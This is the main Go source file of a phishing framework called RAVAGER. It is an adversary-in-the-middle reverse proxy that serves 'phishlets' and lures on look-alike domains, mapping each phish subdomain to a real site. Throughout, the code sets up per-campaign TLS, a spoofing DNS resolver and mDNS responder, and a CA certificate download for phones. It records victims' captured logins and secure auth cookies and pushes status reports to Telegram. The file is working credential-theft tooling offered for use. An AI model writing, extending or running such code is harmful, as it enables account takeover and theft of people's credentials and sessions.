// ── main.go ──────────────────────────────────────────────────
package main

import (
	"context"
	"flag"
	"fmt"
	"log"
	"net"
	"net/http"
	"os"
	"os/signal"
	"path/filepath"
	"runtime"
	"sort"
	"strings"
	"sync"
	"syscall"
	"time"

	"ravager/dashboard"
	"ravager/dns"
	"ravager/proxy"
	evintls "ravager/tls"
)

func main() {
	phishletPath := flag.String("phishlet", "phishlets/example.json", "Seed phishlet used when no campaign is configured yet")
	proxyAddr := flag.String("proxy-addr", ":8080", "Address for the reverse proxy to listen on")
	dashAddr := flag.String("dash-addr", ":8081", "Address for the dashboard to listen on")
	var certFiles, keyFiles stringList
	flag.Var(&certFiles, "cert", "TLS certificate file; repeat for one cert per campaign domain")
	flag.Var(&keyFiles, "key", "TLS private key file; repeat to match each -cert in order")
	redirectHTTP := flag.Bool("http-redirect", true, "Run an HTTP listener that redirects to HTTPS (requires cert/key)")
	dnsAddr := flag.String("dns-addr", "", "Address for the built-in resolver (e.g. 192.168.0.171:53); empty disables it")
	dnsIP := flag.String("dns-ip", "", "Address the phish domains resolve to; empty auto-detects the LAN address")
	mdnsOn := flag.Bool("mdns", true, "Answer mDNS for .local phish domains (needed for phones)")
	domainOverride := flag.String("domain", "", "Retarget the seeded phishlet at this domain")
	caFile := flag.String("ca", "", "CA certificate served at /ca.crt so phones can install it")
	dashCert := flag.String("dash-cert", "", "TLS certificate for the dashboard; empty serves the dashboard over plain HTTP")
	dashKey := flag.String("dash-key", "", "TLS private key for the dashboard")
	logFile := flag.String("log-file", "", "Append log output to this file instead of stderr (needed when running as a service)")
	setupWizard := flag.Bool("setup", false, "Run the interactive first-run wizard before starting the servers")
	dashURLFlag := flag.String("dash-url", "", "Dashboard URL printed by the setup wizard (default: derived from -dash-addr)")
	setupDomain := flag.String("setup-domain", "", "Pre-answer the wizard's domain question (used by the installers for localhost mode)")
	setupMode := flag.String("setup-mode", "", "Pre-answer the wizard's mode question: local (localhost/lab) or vps (production)")
	resetPass := flag.Bool("reset-pass", false, "Mint a new dashboard password, print it once, and exit")
	dailyReport := flag.Bool("daily-report", false, "Send the 24-hour status report to Telegram and exit (for cron)")
	credFile := flag.String("cred-file", "", "Write the dashboard username and password to this file (used by the installers)")
	flag.Parse()

	chdirToInstall()

	// A service has no console, so anything written to stderr is lost. When a
	// log file is named, both the banner and the logger go there.
	if *logFile != "" {
		if err := os.MkdirAll(filepath.Dir(*logFile), 0o755); err == nil || filepath.Dir(*logFile) == "." {
			f, err := os.OpenFile(*logFile, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o644)
			if err != nil {
				log.Fatalf("open log file %s: %v", *logFile, err)
			}
			defer f.Close()
			log.SetOutput(f)
			os.Stdout = f
		}
	}

	// Cron path: no banner, no servers, just the report and exit.
	if *dailyReport {
		proxy.Stats.Open("data")
		store := proxy.NewDataStore("data", nil)
		dashboard.SendDailyReport(store, *logFile)
		return
	}

	printBanner()

	// Telegram client is initialized later via dashboard settings
	store := proxy.NewDataStore("data", nil)
	lures := proxy.NewLureStore("data")
	// All-time visit and click totals live on disk, so a restart does not
	// reset the campaign's reach to zero.
	proxy.Stats.Open("data")
	proxy.BotguardOpen("data")
	campaigns := proxy.NewCampaignStore(filepath.Join("data", "campaigns.json"))
	mgr := proxy.NewManager(store, lures, campaigns)

	// With nothing configured, the -phishlet flag seeds a single campaign so
	// the command line still works exactly as it used to.
	//
	// The seed is only written when the file it names actually exists. A fresh
	// clone has no phishlets/example.json, and seeding a campaign for a missing
	// file leaves the proxy answering 404 on every host with a single "skipping
	// campaign" line in the log — the worst possible first run.
	seedName := strings.TrimSuffix(filepath.Base(*phishletPath), filepath.Ext(*phishletPath))
	if campaigns.Len() == 0 {
		if _, err := os.Stat(*phishletPath); err == nil {
			if err := campaigns.Put(proxy.Campaign{Phishlet: seedName, Domain: *domainOverride, Enabled: true}); err != nil {
				log.Fatalf("Failed to seed campaign: %v", err)
			}
		} else if first := firstPhishlet("phishlets"); first != "" {
			// No -phishlet file, but the directory has one: seed that instead
			// so a clone boots straight into a working campaign.
			seedName = first
			log.Printf("RAVAGER: -phishlet %s not found, seeding phishlets/%s.json", *phishletPath, first)
			if err := campaigns.Put(proxy.Campaign{Phishlet: first, Domain: *domainOverride, Enabled: true}); err != nil {
				log.Fatalf("Failed to seed campaign: %v", err)
			}
		}
	}
	// An explicit -domain still wins for the seeded phishlet.
	if *domainOverride != "" {
		if c, ok := campaigns.Get(seedName); ok {
			c.Domain = *domainOverride
			campaigns.Put(*c)
		}
	}

	if err := mgr.Build(); err != nil {
		log.Fatalf("Failed to initialize proxy engine: %v", err)
	}
	set := mgr.Set()
	if !*setupWizard {
		printCampaigns(mgr, dashURLFor("http", *dashAddr))
	}

	dash := dashboard.NewServer(store, mgr, lures)
	dashboard.StartDomainMonitor(dash)
	dashboard.StartDailyReport(store, *logFile)

	// The panel can live on its own hostname (already pointed at this box).
	// When it does, it is served on :443 by Host, so https://panel.example.com
	// works with no port. Phish hosts still go to the proxy.
	dashHost := dash.DashboardHost()
	if dashHost != "" {
		for _, d := range mgr.Set().Domains() {
			if strings.EqualFold(d, dashHost) {
				dashHost = ""
				break
			}
		}
	}
	rootHandler := http.Handler(mgr)
	if dashHost != "" {
		rootHandler = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			host := r.Host
			if h, _, err := net.SplitHostPort(host); err == nil {
				host = h
			}
			if strings.EqualFold(host, dashHost) {
				dash.ServeHTTP(w, r)
				return
			}
			mgr.ServeHTTP(w, r)
		})
	}

	if *resetPass {
		pw, err := dash.ResetPassword()
		if err != nil {
			log.Fatalf("reset password: %v", err)
		}
		fmt.Printf("\nRAVAGER dashboard login\n  user:     %s\n  password: %s\n", dash.AdminName(), pw)
		fmt.Printf("  (stored as a bcrypt hash in settings.json; printed once)\n\n")
		writeCredFile(*credFile, dash.AdminName(), pw)
		return
	}

	// A fresh install has no operator credentials, no domain, and no lure. The
	// wizard collects the four answers that cannot be guessed and generates
	// everything else, then leaves the process running normally.
	if *setupWizard {
		scheme := "http"
		if *dashCert != "" && *dashKey != "" {
			scheme = "https"
		}
		dashURL := *dashURLFlag
		if dashURL == "" {
			dashURL = dashURLFor(scheme, *dashAddr)
		}
		if err := dash.RunSetup(os.Stdin, os.Stdout, seedName, dashURL, *setupDomain, *setupMode); err != nil {
			log.Fatalf("setup: %v", err)
		}
		if pw := dash.SetupPassword(); pw != "" {
			writeCredFile(*credFile, dash.AdminName(), pw)
		}
		// The wizard wrote settings.json and data/campaigns.json. Starting the
		// servers here would block the caller, and the caller is an installer
		// that still has a certificate to issue before the service starts.
		fmt.Fprint(os.Stdout, "\n  Setup written. Start the service to serve it:\n")
		if runtime.GOOS == "windows" {
			fmt.Fprint(os.Stdout, "    Restart-Service RAVAGER\n\n")
		} else {
			fmt.Fprint(os.Stdout, "    systemctl restart ravager\n\n")
		}
		return
	} else if pw := dash.SetupPassword(); pw != "" {
		// A password minted outside the wizard still has to reach the operator,
		// or the dashboard is locked with a key nobody holds.
		fmt.Printf("\nRAVAGER dashboard login\n  user:     %s\n  password: %s\n", dash.AdminName(), pw)
		fmt.Printf("  (change it in Settings > Account; it is not printed again)\n\n")
		writeCredFile(*credFile, dash.AdminName(), pw)
	}

	dashSrv := &http.Server{Addr: *dashAddr, Handler: dash}
	dashTLS := *dashCert != "" && *dashKey != ""
	if (*dashCert == "") != (*dashKey == "") {
		log.Fatalf("-dash-cert and -dash-key must be given together")
	}
	go func() {
		if dashTLS {
			log.Printf("RAVAGER Dashboard listening on %s", dashURLFor("https", *dashAddr))
			if err := dashSrv.ListenAndServeTLS(*dashCert, *dashKey); err != nil && err != http.ErrServerClosed {
				log.Fatalf("Dashboard server failed: %v", err)
			}
			return
		}
		log.Printf("RAVAGER Dashboard listening on %s", dashURLFor("http", *dashAddr))
		if err := dashSrv.ListenAndServe(); err != nil && err != http.ErrServerClosed {
			log.Fatalf("Dashboard server failed: %v", err)
		}
	}()

	if len(certFiles) != len(keyFiles) {
		log.Fatalf("-cert and -key must be given the same number of times (got %d and %d)", len(certFiles), len(keyFiles))
	}
	// Each pair is served on the same listener and selected by SNI, so two
	// campaigns on two domains never need the same wildcard.
	pairs := make([]evintls.Pair, 0, len(certFiles))
	for i := range certFiles {
		pairs = append(pairs, evintls.Pair{CertFile: certFiles[i], KeyFile: keyFiles[i]})
	}
	useTLS := len(pairs) > 0

	if useTLS && *redirectHTTP {
		go func() {
			redirect := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if r.URL.Path == "/ca.crt" && *caFile != "" {
					data, err := os.ReadFile(*caFile)
					if err != nil {
						http.Error(w, "no CA", http.StatusNotFound)
						return
					}
					w.Header().Set("Content-Type", "application/x-x509-ca-cert")
					w.Header().Set("Content-Disposition", `attachment; filename="ravager-ca.crt"`)
					w.Write(data)
					return
				}
				target := fmt.Sprintf("https://%s%s", r.Host, r.URL.RequestURI())
				http.Redirect(w, r, target, http.StatusMovedPermanently)
			})
			log.Printf("HTTP->HTTPS redirect listening on :80")
			if err := http.ListenAndServe(":80", redirect); err != nil {
				log.Printf("redirect server: %v", err)
			}
		}()
	}

	domains := set.Domains()
	if useTLS && len(domains) > 1 {
		log.Printf("Note: %d domains are served — the TLS pair must cover all of them (%s)", len(domains), strings.Join(domains, ", "))
	}

	if useTLS && *dnsAddr != "" {
		ip := net.ParseIP(*dnsIP)
		if ip == nil {
			ip = lanIP()
		}
		if ip == nil {
			log.Printf("DNS: could not determine a LAN address, resolver disabled")
		} else if len(domains) == 0 {
			log.Printf("DNS: no campaign domains to answer for, resolver disabled")
		} else {
			srv := dns.New(domains, ip, 30)
			if err := srv.Listen(*dnsAddr); err != nil {
				log.Printf("DNS: listen %s: %v", *dnsAddr, err)
			} else {
				srv.Serve()
				defer srv.Close()
				log.Printf("DNS resolver on %s: *.%s -> %s", *dnsAddr, strings.Join(domains, ", *."), ip)
				if *caFile != "" {
					log.Printf("CA download: http://%s/ca.crt", ip)
				}
			}
		}
	}

	// A .local phish domain is resolved by mDNS on phones, never by unicast
	// DNS, so the responder is what actually makes the lure work there.
	if useTLS && *mdnsOn {
		var local []string
		for _, d := range domains {
			if strings.HasSuffix(d, ".local") {
				local = append(local, d)
			}
		}
		if len(local) > 0 {
			ip := net.ParseIP(*dnsIP)
			if ip == nil {
				ip = lanIP()
			}
			if ip != nil {
				md := dns.NewMDNS(local, ip)
				if err := md.Listen(); err != nil {
					log.Printf("mDNS: %v", err)
				} else {
					md.Serve()
					defer md.Close()
					log.Printf("mDNS responder: *.%s -> %s", strings.Join(local, ", *."), ip)
				}
			}
		}
	}

	server := &http.Server{
		Addr:    *proxyAddr,
		Handler: rootHandler,
	}
	if useTLS {
		// Certbot rewrites each pair in place on renewal, so every certificate is
		// re-read when its files change instead of being pinned to startup.
		reloader, err := evintls.NewReloaderPairs(pairs)
		if err != nil {
			log.Fatalf("TLS certificate: %v", err)
		}
		// The dashboard reports TLS from the certificates this process actually
		// holds, not from a dial. On a lab box the phish domains resolve to
		// loopback, where an unrelated service can own :443, so a dial says
		// nothing about whether the proxy is ready to serve.
		dashboard.SetCertLookup(func(host string) (string, string, bool) {
			s, ok := reloader.Covers(host)
			if !ok {
				return "", "", false
			}
			return s.Issuer, s.Expires, true
		})
		dashboard.SetCertNames(func() []string { return reloader.Names() })
		log.Printf("TLS: serving %d pair(s) by SNI: %s", len(pairs), strings.Join(reloader.Names(), ", "))
		server.TLSConfig = reloader.Config()
	} else {
		log.Printf("WARNING: running without TLS. Secure auth cookies will NOT be captured.")
	}
	warnShadowedLoopback(*proxyAddr, domains)
	if useTLS {
		log.Printf("RAVAGER Reverse Proxy listening on %s", dashURLFor("https", *proxyAddr))
	} else {
		log.Printf("RAVAGER Reverse Proxy listening on %s", dashURLFor("http", *proxyAddr))
	}

	// systemd stops the unit with SIGTERM, and the Windows SCM sends a stop
	// request. Without a handler the process dies the instant the signal lands,
	// cutting whatever capture is mid-flight and leaving the last
	// victims.jsonl rename racing the exit. Draining first means a restart
	// never loses a login that was already in progress.
	stopCh := make(chan struct{})
	var stopOnce sync.Once
	requestStop := func() { stopOnce.Do(func() { close(stopCh) }) }
	drained := make(chan struct{})
	go func() {
		<-stopCh
		ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
		defer cancel()
		if err := server.Shutdown(ctx); err != nil {
			log.Printf("RAVAGER: proxy shutdown: %v", err)
		}
		if err := dashSrv.Shutdown(ctx); err != nil {
			log.Printf("RAVAGER: dashboard shutdown: %v", err)
		}
		close(drained)
	}()

	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, os.Interrupt, syscall.SIGTERM)
	go func() {
		sig := <-sigCh
		log.Printf("RAVAGER: %s received, draining", sig)
		requestStop()
	}()

	// Under the Windows SCM the process must answer the control protocol or the
	// SCM kills it after the start timeout. The bridge reports SERVICE_RUNNING
	// and forwards stop requests into the same drain path as SIGTERM.
	go func() {
		runAsService(func(scmStop <-chan struct{}) error {
			<-scmStop
			requestStop()
			<-drained
			return nil
		})
	}()

	if useTLS {
		if err := server.ListenAndServeTLS("", ""); err != nil && err != http.ErrServerClosed {
			log.Fatalf("HTTPS server failed: %v", err)
		}
	} else {
		if err := server.ListenAndServe(); err != nil && err != http.ErrServerClosed {
			log.Fatalf("Proxy server failed: %v", err)
		}
	}
	select {
	case <-stopCh:
		<-drained
	default:
	}
	log.Printf("RAVAGER: stopped")
}

// firstPhishlet returns the name of the first phishlet file in dir, without
// its extension, so a clone with no -phishlet flag still boots with a working
// campaign instead of an empty engine set.
// writeCredFile records the dashboard login for the installer summary. The file
// is best-effort: a missing path or a write error never fails the install.
func writeCredFile(path, user, pass string) {
	if path == "" {
		return
	}
	body := fmt.Sprintf("user=%s\npass=%s\n", user, pass)
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		log.Printf("RAVAGER: could not write credential file %s: %v", path, err)
	}
}

// chdirToInstall moves the process to the directory holding the binary when the
// current directory is not an install root. The Windows SCM starts a service in
// System32 regardless of AppDirectory, so without this the service reads a
// settings.json and data/ from System32 and ignores the real install.
func chdirToInstall() {
	exe, err := os.Executable()
	if err != nil {
		return
	}
	dir := filepath.Dir(exe)
	if dir == "" || dir == "." {
		return
	}
	if _, err := os.Stat(filepath.Join(dir, "phishlets")); err != nil {
		if _, err2 := os.Stat(filepath.Join(dir, "settings.json")); err2 != nil {
			return
		}
	}
	if cwd, err := os.Getwd(); err == nil {
		if cwd == dir {
			return
		}
		// A developer running from the repo root keeps the repo as cwd.
		if _, err := os.Stat(filepath.Join(cwd, "phishlets")); err == nil {
			return
		}
	}
	if err := os.Chdir(dir); err != nil {
		log.Printf("RAVAGER: could not chdir to %s: %v", dir, err)
	}
}

// printCampaigns writes the host map for every live campaign. It runs before the
// wizard and again after it, so the operator sees the campaign the wizard built.
func printCampaigns(mgr *proxy.Manager, dashURL string) {
	set := mgr.Set()
	for _, e := range set.Engines() {
		p := mgr.Phishlet(e.Name())
		if p == nil {
			continue
		}
		fmt.Printf("RAVAGER campaign %s: domain=%s hosts=%d\n", e.Name(), e.Domain(), len(e.Hosts()))
		for _, h := range p.ProxyHosts {
			fmt.Printf("  %s.%s -> %s.%s\n", h.PhishSub, p.PhishDomain, h.OrigSub, h.Domain)
		}
	}
	if set.Len() == 0 {
		fmt.Printf("RAVAGER: no campaigns enabled — enable one from the dashboard on %s\n", dashURL)
	}
}

// dashURLFor builds a browsable dashboard URL from a listen address. A listen
// address may be ":8081", "127.0.0.1:8081" or "0.0.0.0:8081"; a wildcard or
// empty host is shown as localhost, any concrete host is kept as given.
func dashURLFor(scheme, addr string) string {
	host, port, err := net.SplitHostPort(addr)
	if err != nil {
		host, port = "", strings.TrimPrefix(addr, ":")
	}
	if host == "" || host == "0.0.0.0" || host == "::" || host == "[::]" {
		host = "localhost"
	}
	if port == "" {
		return scheme + "://" + host
	}
	return scheme + "://" + net.JoinHostPort(host, port)
}

func firstPhishlet(dir string) string {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return ""
	}
	names := make([]string, 0, len(entries))
	for _, e := range entries {
		if e.IsDir() || !strings.HasSuffix(strings.ToLower(e.Name()), ".json") {
			continue
		}
		names = append(names, strings.TrimSuffix(e.Name(), filepath.Ext(e.Name())))
	}
	if len(names) == 0 {
		return ""
	}
	sort.Strings(names)
	return names[0]
}

// warnShadowedLoopback reports the one failure mode that looks like a broken
// lure but is not: another process already owns 127.0.0.1 on the proxy port.
//
// The proxy binds the wildcard address, so a listener that bound loopback
// first still wins every connection a browser makes to 127.0.0.1 — and a lab
// hosts file points every phish domain exactly there. The proxy is healthy,
// the certificate is fine, and the browser talks to a stranger. Nothing in the
// request path can detect that, so it is checked once at startup.
func warnShadowedLoopback(addr string, domains []string) {
	_, port, err := net.SplitHostPort(addr)
	if err != nil || port == "" {
		return
	}
	ln, err := net.Listen("tcp", net.JoinHostPort("127.0.0.1", port))
	if err == nil {
		ln.Close()
		return
	}
	log.Printf("WARNING: 127.0.0.1:%s is already in use by another process.", port)
	log.Printf("  A browser resolving a phish domain to 127.0.0.1 reaches that process, not this one,")
	log.Printf("  so lures appear dead and the Domains page reports no TLS.")
	log.Printf("  Fix either by stopping the other listener, or by pointing the phish domains at")
	log.Printf("  this machine's LAN address instead of 127.0.0.1 in the hosts file:")
	if ip := lanIP(); ip != nil {
		for _, d := range domains {
			log.Printf("    %s %s", ip, d)
		}
	}
}

// stringList collects a flag that may be repeated on the command line.
type stringList []string

func (s *stringList) String() string { return strings.Join(*s, ",") }

func (s *stringList) Set(v string) error {
	*s = append(*s, v)
	return nil
}

// lanIP returns the address of the local network interface.
//
// Dialling a public address to discover it is not reliable here: a VPN or
// Tailscale client takes over the default route and the answer is the tunnel
// address, which no phone on the LAN can reach. Interfaces are scored instead.
func lanIP() net.IP {
	ifaces, err := net.Interfaces()
	if err != nil {
		return nil
	}
	var cands []ifaceAddr
	for _, ifi := range ifaces {
		if ifi.Flags&net.FlagUp == 0 || ifi.Flags&net.FlagLoopback != 0 {
			continue
		}
		if virtualIface(ifi.Name) {
			continue
		}
		addrs, err := ifi.Addrs()
		if err != nil {
			continue
		}
		for _, a := range addrs {
			n, ok := a.(*net.IPNet)
			if !ok {
				continue
			}
			ip := n.IP.To4()
			if ip == nil || ip.IsLoopback() || ip.IsLinkLocalUnicast() {
				continue
			}
			if ip[0] == 100 && ip[1] >= 64 && ip[1] <= 127 {
				continue // CGNAT, which is where Tailscale lives
			}
			ones, _ := n.Mask.Size()
			cands = append(cands, ifaceAddr{ip: ip, ones: ones})
		}
	}
	return chooseLANIP(cands)
}

type ifaceAddr struct {
	ip   net.IP
	ones int
}

// chooseLANIP prefers a real subnet on a private range: a /24 beats a /32 host
// route, and a 192.168 address beats a 10.x one, because VPN clients commonly
// hand out single-address host routes.
func chooseLANIP(cands []ifaceAddr) net.IP {
	var best net.IP
	bestScore := -1
	for _, c := range cands {
		score := 0
		switch {
		case c.ones >= 24 && c.ones <= 30:
			score += 40
		case c.ones >= 16:
			score += 20
		}
		if c.ip.IsPrivate() {
			score += 20
		}
		if c.ip[0] == 192 && c.ip[1] == 168 {
			score += 15
		} else if c.ip[0] == 10 {
			score += 5
		}
		// Equal scores resolve to the lower address so the choice never
		// depends on the order Windows enumerates adapters.
		if score > bestScore || (score == bestScore && best != nil && c.ip.String() < best.String()) {
			best = c.ip
			bestScore = score
		}
	}
	return best
}

// virtualIface reports whether name belongs to a VPN, container or virtual
// switch adapter rather than the physical network.
func virtualIface(name string) bool {
	n := strings.ToLower(name)
	for _, bad := range []string{
		"tailscale", "vpn", "wsl", "vethernet", "vmware", "virtualbox",
		"hyper-v", "bluetooth", "docker", "tap", "tun", "zerotier",
	} {
		if strings.Contains(n, bad) {
			return true
		}
	}
	return false
}
